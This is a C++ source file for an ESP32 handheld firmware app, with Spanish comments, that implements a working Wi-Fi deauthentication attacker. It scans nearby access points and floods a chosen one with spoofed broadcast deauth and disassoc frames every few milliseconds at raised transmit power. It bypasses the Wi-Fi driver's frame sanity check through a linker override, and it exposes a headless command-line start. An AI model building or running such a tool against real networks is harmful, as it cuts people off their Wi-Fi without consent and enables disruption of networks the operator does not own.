#include "../App.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include <string.h>


// Create an enum for the states of the app, this will be edited later
enum {
    DEAUTH_SCANNING_AP,
    DEAUTH_SHOW_AP,
    DEAUTH_ATTACK_AP,
} deauth_state_t;


/*
    Deauther (motor de Minino)

    Escanea APs en segundo plano, deja elegir uno con UP/DOWN y exige una
    segunda confirmacion antes de transmitir. Las tramas salen como deauth y
    disassoc broadcast desde el BSSID del AP elegido, en su canal.

    El driver net80211 descarta deauth salvo que ieee80211_raw_frame_sanity_check()
    devuelva 0. El sketch redefine la funcion y el Makefile enlaza con
    -Wl,--allow-multiple-definition para que esta definicion gane.

    Limite real: los AP WPA3 (o WPA2/WPA3 con PMF obligatorio) ignoran las
    tramas de deauth por diseno. La app lo marca con 'P' y avisa en la
    pantalla de confirmacion.
*/

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg1, int32_t arg2, int32_t arg3) {
    (void)arg1;
    (void)arg2;
    (void)arg3;
    return 0;
}

static constexpr uint8_t DEAUTH_MAX_APS = 16;
static constexpr uint8_t DEAUTH_SSID_LEN = 20;
static constexpr uint16_t DEAUTH_SEND_INTERVAL_MS = 4;
static constexpr uint8_t DEAUTH_MAX_CHANNEL = 14;
static constexpr uint8_t DEAUTH_REASON = 1;  // unspecified, aceptado por mas clientes
static constexpr int8_t DEAUTH_TX_POWER = 84;  // 21 dBm en pasos de 0.25 dBm

typedef struct {
    char ssid[DEAUTH_SSID_LEN + 1];
    uint8_t bssid[6];
    uint8_t channel;
    int32_t rssi;
    char auth;
    bool pmf;
} deauth_ap_t;

static AppManager_t* deauther_app_manager = nullptr;
static deauth_ap_t deauth_aps[DEAUTH_MAX_APS];
static uint8_t deauth_ap_count = 0;
static uint8_t deauth_selected = 0;
static bool deauth_armed = false;
static bool deauth_running = false;
static bool deauth_scanning = false;
static bool deauth_tx_blocked = false;
static uint32_t deauth_frames = 0;
static uint32_t deauth_errors = 0;
static uint32_t deauth_last_send_ms = 0;
static uint32_t deauth_last_draw_ms = 0;
static bool deauth_send_disassoc = false;
static int8_t deauth_autostart_index = -1;

static bool deauth_start(void);

static char deauth_auth_char(wifi_auth_mode_t mode) {
    switch (mode) {
        case WIFI_AUTH_OPEN: return 'O';
        case WIFI_AUTH_WEP: return 'W';
        case WIFI_AUTH_WPA_PSK:
        case WIFI_AUTH_WPA2_PSK:
        case WIFI_AUTH_WPA_WPA2_PSK: return '2';
        case WIFI_AUTH_WPA3_PSK:
        case WIFI_AUTH_WPA2_WPA3_PSK: return 'P';
        default: return 'E';
    }
}

static bool deauth_is_pmf(wifi_auth_mode_t mode) {
    return mode == WIFI_AUTH_WPA3_PSK || mode == WIFI_AUTH_WPA2_WPA3_PSK;
}

static void deauth_draw_list(void) {
    display.clearDisplay();
    display.setTextSize(1);
    display.setTextColor(SSD1306_WHITE);

    display.setCursor(0, 0);
    if (deauth_scanning) {
        display.print("DEAUTH  scanning");
    } else {
        display.printf("DEAUTH APs:%u", deauth_ap_count);
    }
    display.drawFastHLine(0, 9, 128, SSD1306_WHITE);

    if (deauth_scanning) {
        display.setCursor(8, 28);
        display.println("Scanning APs...");
        display.setCursor(8, 40);
        display.println("L: cancel");
    } else if (deauth_ap_count == 0) {
        display.setCursor(8, 28);
        display.println("No APs found");
        display.setCursor(8, 40);
        display.println("R: scan again");
    } else {
        uint8_t pivot = 0;
        if (deauth_ap_count > 4) {
            pivot = (deauth_selected > 1) ? (uint8_t)(deauth_selected - 1) : 0;
            if (pivot + 4 > deauth_ap_count) {
                pivot = (uint8_t)(deauth_ap_count - 4);
            }
        }
        const uint8_t visible = (deauth_ap_count < 4) ? deauth_ap_count : 4;
        for (uint8_t i = 0; i < visible; i++) {
            const uint8_t idx = (uint8_t)(pivot + i);
            const uint8_t y = (uint8_t)(12 + (i * 11));
            display.setCursor(0, y);
            display.print((idx == deauth_selected) ? ">" : " ");
            display.printf("%-11.11s C%-2u%3ld%c",
                           deauth_aps[idx].ssid,
                           deauth_aps[idx].channel,
                           (long)deauth_aps[idx].rssi,
                           deauth_aps[idx].auth);
        }
    }

    display.setCursor(0, 56);
    display.print("<Back U/D R:Arm");
    display.display();
}

static void deauth_draw_confirm(void) {
    if (deauth_selected >= deauth_ap_count) {
        return;
    }

    const deauth_ap_t* ap = &deauth_aps[deauth_selected];

    display.clearDisplay();
    display.setTextSize(1);
    display.setTextColor(SSD1306_WHITE);
    display.setCursor(18, 0);
    display.println("!! ARM DEAUTH !!");
    display.setCursor(0, 16);
    display.printf("%.18s", ap->ssid);
    display.setCursor(0, 26);
    display.printf("CH:%u RSSI:%ld", ap->channel, (long)ap->rssi);
    display.setCursor(0, 36);
    display.print(ap->pmf ? "PMF: may ignore" : "Broadcast deauth");
    display.setCursor(0, 48);
    display.println("RIGHT: START");
    display.setCursor(0, 56);
    display.println("LEFT: CANCEL");
    display.display();
}

static void deauth_draw_attack(void) {
    if (deauth_selected >= deauth_ap_count) {
        return;
    }

    const deauth_ap_t* ap = &deauth_aps[deauth_selected];

    display.clearDisplay();
    display.setTextSize(1);
    display.setTextColor(SSD1306_WHITE);
    display.setCursor(12, 0);
    display.println("DEAUTH ACTIVE");
    display.setCursor(0, 14);
    display.printf("%.18s", ap->ssid);
    display.setCursor(0, 26);
    display.printf("CH:%u BCAST%s", ap->channel, ap->pmf ? " PMF" : "");
    display.setCursor(0, 38);
    display.printf("Frames:%lu", (unsigned long)deauth_frames);
    display.setCursor(0, 48);
    display.printf("Errors:%lu", (unsigned long)deauth_errors);
    display.setCursor(0, 56);
    display.print("R:STOP L:BACK");
    display.display();
}

static void deauth_draw_blocked(void) {
    display.clearDisplay();
    display.setTextSize(1);
    display.setTextColor(SSD1306_WHITE);
    display.setCursor(24, 4);
    display.println("TX BLOCKED");
    display.setCursor(0, 20);
    display.println("Linker override");
    display.setCursor(0, 32);
    display.println("missing: rebuild");
    display.setCursor(0, 44);
    display.println("make upload");
    display.setCursor(0, 56);
    display.println("L: Back");
    display.display();
}

static void deauth_sort_by_rssi(void) {
    for (uint8_t i = 0; i + 1 < deauth_ap_count; i++) {
        for (uint8_t j = 0; j + 1 < deauth_ap_count - i; j++) {
            if (deauth_aps[j].rssi < deauth_aps[j + 1].rssi) {
                deauth_ap_t tmp = deauth_aps[j];
                deauth_aps[j] = deauth_aps[j + 1];
                deauth_aps[j + 1] = tmp;
            }
        }
    }
}

static bool deauth_bssid_known(const uint8_t* bssid) {
    for (uint8_t i = 0; i < deauth_ap_count; i++) {
        if (memcmp(deauth_aps[i].bssid, bssid, 6) == 0) {
            return true;
        }
    }
    return false;
}

static void deauth_add_candidate(const deauth_ap_t* cand) {
    if (deauth_bssid_known(cand->bssid)) {
        return;
    }

    if (deauth_ap_count < DEAUTH_MAX_APS) {
        deauth_aps[deauth_ap_count++] = *cand;
        return;
    }

    // Lista llena: conservar los 16 APs con mejor RSSI.
    uint8_t weakest = 0;
    for (uint8_t i = 1; i < DEAUTH_MAX_APS; i++) {
        if (deauth_aps[i].rssi < deauth_aps[weakest].rssi) {
            weakest = i;
        }
    }
    if (cand->rssi > deauth_aps[weakest].rssi) {
        deauth_aps[weakest] = *cand;
    }
}

static void deauth_fill_aps(int16_t found) {
    deauth_ap_count = 0;
    deauth_selected = 0;

    for (int16_t i = 0; i < found; i++) {
        const uint8_t* bssid = WiFi.BSSID(i);
        const uint8_t channel = (uint8_t)WiFi.channel(i);
        if (bssid == nullptr || channel == 0 || channel > DEAUTH_MAX_CHANNEL) {
            continue;
        }

        bool bssid_zero = true;
        for (uint8_t b = 0; b < 6; b++) {
            if (bssid[b] != 0) {
                bssid_zero = false;
                break;
            }
        }
        if (bssid_zero) {
            continue;
        }

        deauth_ap_t cand;
        memset(&cand, 0, sizeof(cand));

        const String ssid = WiFi.SSID(i);
        if (ssid.length() == 0) {
            strncpy(cand.ssid, "<hidden>", DEAUTH_SSID_LEN);
        } else {
            strncpy(cand.ssid, ssid.c_str(), DEAUTH_SSID_LEN);
        }
        cand.ssid[DEAUTH_SSID_LEN] = '\0';

        memcpy(cand.bssid, bssid, 6);
        cand.channel = channel;
        cand.rssi = WiFi.RSSI(i);
        const wifi_auth_mode_t mode = WiFi.encryptionType(i);
        cand.auth = deauth_auth_char(mode);
        cand.pmf = deauth_is_pmf(mode);

        deauth_add_candidate(&cand);
    }

    deauth_sort_by_rssi();
}

static void deauth_scan_start(void) {
    deauth_running = false;
    deauth_armed = false;
    deauth_tx_blocked = false;
    deauth_scanning = true;
    deauth_ap_count = 0;
    deauth_selected = 0;

    display.clearDisplay();
    display.setTextSize(1);
    display.setTextColor(SSD1306_WHITE);
    display.setCursor(12, 26);
    display.println("Scanning APs...");
    display.display();

    WiFi.mode(WIFI_STA);
    WiFi.disconnect(false, false);
    WiFi.scanDelete();

    const int16_t rc = WiFi.scanNetworks(true, true);
    if (rc == WIFI_SCAN_FAILED) {
        deauth_scanning = false;
        deauth_draw_list();
    }
}

static void deauth_scan_poll(void) {
    if (!deauth_scanning) {
        return;
    }

    const int16_t found = WiFi.scanComplete();
    if (found == WIFI_SCAN_RUNNING) {
        return;
    }

    if (found < 0) {
        deauth_scanning = false;
        deauth_ap_count = 0;
        deauth_autostart_index = -1;
        deauth_draw_list();
        return;
    }

    deauth_fill_aps(found);
    WiFi.scanDelete();
    deauth_scanning = false;

    Serial.printf("Deauther: %u APs\n", deauth_ap_count);
    for (uint8_t i = 0; i < deauth_ap_count; i++) {
        Serial.printf("  [%u] %-20.20s ch=%u rssi=%ld auth=%c pmf=%d\n",
                      i,
                      deauth_aps[i].ssid,
                      deauth_aps[i].channel,
                      (long)deauth_aps[i].rssi,
                      deauth_aps[i].auth,
                      deauth_aps[i].pmf ? 1 : 0);
    }

    if (deauth_autostart_index >= 0) {
        const uint8_t idx = (uint8_t)deauth_autostart_index;
        deauth_autostart_index = -1;
        if (idx < deauth_ap_count) {
            deauth_selected = idx;
            if (deauth_start()) {
                deauth_draw_attack();
            } else {
                deauth_draw_list();
            }
        } else {
            deauth_draw_list();
        }
    } else {
        deauth_draw_list();
    }
}

static void deauth_scan_cancel(void) {
    esp_wifi_scan_stop();
    WiFi.scanDelete();
    deauth_scanning = false;
    deauth_ap_count = 0;
    deauth_selected = 0;
    deauth_draw_list();
}

static void deauth_send_frame(const uint8_t* bssid, bool disassoc) {
    uint8_t frame[26];

    frame[0] = disassoc ? 0xA0 : 0xC0;  // disassociation / deauthentication
    frame[1] = 0x00;
    frame[2] = 0x00;  // duration
    frame[3] = 0x00;
    memset(&frame[4], 0xFF, 6);       // destination: broadcast
    memcpy(&frame[10], bssid, 6);     // source: AP
    memcpy(&frame[16], bssid, 6);     // BSSID
    frame[22] = 0x00;                 // sequence, overwritten by the driver
    frame[23] = 0x00;
    frame[24] = DEAUTH_REASON;
    frame[25] = 0x00;

    const esp_err_t err =
        esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), true);
    if (err == ESP_OK) {
        deauth_frames++;
    } else {
        deauth_errors++;
        if (deauth_errors == 1) {
            Serial.printf("Deauther: tx error 0x%x\n", err);
        }
        if (err == ESP_ERR_INVALID_ARG) {
            deauth_tx_blocked = true;
        }
    }
}

static bool deauth_start(void) {
    if (deauth_selected >= deauth_ap_count) {
        return false;
    }

    const deauth_ap_t* ap = &deauth_aps[deauth_selected];

    WiFi.mode(WIFI_STA);
    WiFi.disconnect(false, false);
    esp_wifi_set_ps(WIFI_PS_NONE);

    const esp_err_t txp = esp_wifi_set_max_tx_power(DEAUTH_TX_POWER);
    if (txp != ESP_OK) {
        Serial.printf("Deauther: tx power failed (%d)\n", txp);
    }

    const esp_err_t set_err =
        esp_wifi_set_channel(ap->channel, WIFI_SECOND_CHAN_NONE);
    uint8_t primary = 0;
    wifi_second_chan_t second = WIFI_SECOND_CHAN_NONE;
    const esp_err_t get_err = esp_wifi_get_channel(&primary, &second);
    if (set_err != ESP_OK || get_err != ESP_OK || primary != ap->channel) {
        Serial.printf("Deauther: channel %u failed (set=%d get=%d ch=%u)\n",
                      ap->channel, set_err, get_err, primary);
        return false;
    }

    deauth_frames = 0;
    deauth_errors = 0;
    deauth_tx_blocked = false;
    deauth_armed = false;
    deauth_running = true;
    deauth_send_disassoc = false;
    deauth_last_send_ms = millis() - DEAUTH_SEND_INTERVAL_MS;
    deauth_last_draw_ms = millis();

    Serial.printf("Deauther started: %s ch=%u bssid=%02X:%02X:%02X:%02X:%02X:%02X pmf=%d\n",
                  ap->ssid,
                  ap->channel,
                  ap->bssid[0], ap->bssid[1], ap->bssid[2],
                  ap->bssid[3], ap->bssid[4], ap->bssid[5],
                  ap->pmf ? 1 : 0);
    return true;
}

static void deauth_stop(void) {
    const bool was_running = deauth_running;
    deauth_running = false;
    WiFi.disconnect(false, false);
    if (was_running) {
        Serial.printf("Deauther stopped: frames=%lu errors=%lu\n",
                      (unsigned long)deauth_frames,
                      (unsigned long)deauth_errors);
    }
}

// Arranque headless desde el CLI: -1 = flujo normal con botones.
void app_deauther_request_start(uint8_t index) {
    deauth_autostart_index = (int8_t)index;
}

void app_deauther_stop(void) {
    deauth_stop();
    if (deauther_app_manager != nullptr && deauth_ap_count > 0) {
        deauth_draw_list();
    }
}

static void deauther_button_handler(Button2& btn) {
    const uint8_t id = (uint8_t)btn.getID();

    if (id == BUTTON_LEFT) {
        if (deauth_scanning) {
            deauth_scan_cancel();
        } else if (deauth_running) {
            deauth_stop();
            deauth_draw_list();
        } else if (deauth_armed) {
            deauth_armed = false;
            deauth_draw_list();
        } else if (deauth_tx_blocked) {
            deauth_tx_blocked = false;
            deauth_draw_list();
        } else if (deauther_app_manager != nullptr) {
            deauther_app_manager->go_to_app(app_main_menu_id);
        }
        return;
    }

    if (id == BUTTON_RIGHT) {
        if (deauth_scanning) {
            return;
        }
        if (deauth_running) {
            deauth_stop();
            deauth_draw_list();
        } else if (deauth_tx_blocked) {
            deauth_tx_blocked = false;
            deauth_draw_list();
        } else if (deauth_armed) {
            if (deauth_start()) {
                deauth_draw_attack();
            } else {
                deauth_armed = false;
                deauth_draw_list();
            }
        } else if (deauth_ap_count > 0) {
            deauth_armed = true;
            deauth_draw_confirm();
        } else {
            deauth_scan_start();
        }
        return;
    }

    if (!deauth_running && !deauth_armed && !deauth_scanning &&
        deauth_ap_count > 0 && (id == BUTTON_UP || id == BUTTON_DOWN)) {
        if (id == BUTTON_UP) {
            deauth_selected = (deauth_selected == 0)
                                  ? (uint8_t)(deauth_ap_count - 1)
                                  : (uint8_t)(deauth_selected - 1);
        } else {
            deauth_selected = (uint8_t)((deauth_selected + 1) % deauth_ap_count);
        }
        deauth_draw_list();
    }
}


/**
* This is the real entry point
* from here once the app is initialized, it start scanning for APs
*/
void app_deauther_init(void* context) {
    app_context_t* app_context = (app_context_t*)context;
    deauther_app_manager = app_context->app_manager;

    deauth_armed = false;
    deauth_running = false;
    deauth_scanning = false;
    deauth_tx_blocked = false;
    deauth_ap_count = 0;
    deauth_selected = 0;

    radiosPowerDown(); // Set Radios Power Down, need to see if on the menu is added
    clearButtonHandlers(); // Clear the button handlers

    // Set the buttons handler
    btn_up.setReleasedHandler(deauther_button_handler);
    btn_down.setReleasedHandler(deauther_button_handler);
    btn_left.setReleasedHandler(deauther_button_handler);
    btn_right.setReleasedHandler(deauther_button_handler);

    // Start scanning
    deauth_scan_start();
}



void app_deauther_run(void* context) {
    (void)context;
    pollButtons();




    // AT FIRST THIS PART I WILL CHANGE IT
    deauth_scan_poll();





    if (!deauth_running) {
        return;
    }

    const uint32_t now = millis();
    if (now - deauth_last_send_ms >= DEAUTH_SEND_INTERVAL_MS) {
        deauth_last_send_ms = now;
        deauth_send_frame(deauth_aps[deauth_selected].bssid,
                          deauth_send_disassoc);
        deauth_send_disassoc = !deauth_send_disassoc;
    }

    if (deauth_tx_blocked) {
        deauth_stop();
        deauth_draw_blocked();
        return;
    }

    if (now - deauth_last_draw_ms >= 500) {
        deauth_last_draw_ms = now;
        deauth_draw_attack();
    }
}


// Deinit the app and return to the main menu
void app_deauther_deinit(void* context) {
    (void)context;
    deauth_stop();
    esp_wifi_scan_stop();
    WiFi.scanDelete();
    WiFi.mode(WIFI_OFF);
    clearButtonHandlers();
    deauther_app_manager = nullptr;
    deauth_armed = false;
    deauth_scanning = false;
    deauth_tx_blocked = false;
    display.clearDisplay();
    display.display();
}


// App event handler
bool app_deauther_event(void* context, uint32_t event) {
    (void)context;
    (void)event;
    return false;
}
